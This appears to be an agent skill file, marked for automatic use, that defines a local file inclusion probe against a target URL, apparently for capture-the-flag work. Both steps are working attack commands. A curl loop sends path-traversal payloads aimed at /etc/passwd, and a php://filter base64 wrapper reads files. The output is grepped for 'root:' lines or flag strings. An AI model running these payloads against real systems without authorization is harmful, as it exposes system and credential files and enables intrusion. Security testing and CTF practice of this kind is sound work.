---
id: gap-web-lfi-probe
name: Local file inclusion probe
description: Test path-traversal and PHP-wrapper payloads for local file disclosure.
category: web
triggers: [lfi, local file inclusion, path traversal, php wrapper]
tools: [curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 84
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-sunset-sunrise-e41240]
references: [skill:web-category-overview, skill:challenge-sunset-sunrise-e41240]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# LFI probe

## Steps

### 1. Try traversal encodings

```bash
for p in '../../../../etc/passwd' '....//....//....//etc/passwd' \
         '..%2f..%2f..%2f..%2fetc%2fpasswd' '/etc/passwd'; do
  echo "== $p"
  curl -sS --path-as-is --max-time 10 -G --data-urlencode "file=$p" "{target}" 2>/dev/null \
    | grep -aE 'root:|flag\{' | head -5
done
```

### 2. Try PHP filters

```bash
curl -sS --max-time 10 -G \
  --data-urlencode "file=php://filter/convert.base64-encode/resource=/etc/passwd" \
  "{target}" 2>/dev/null | head -c 2000
```

## Expected

`root:x:0` or the flag in a disclosed file.
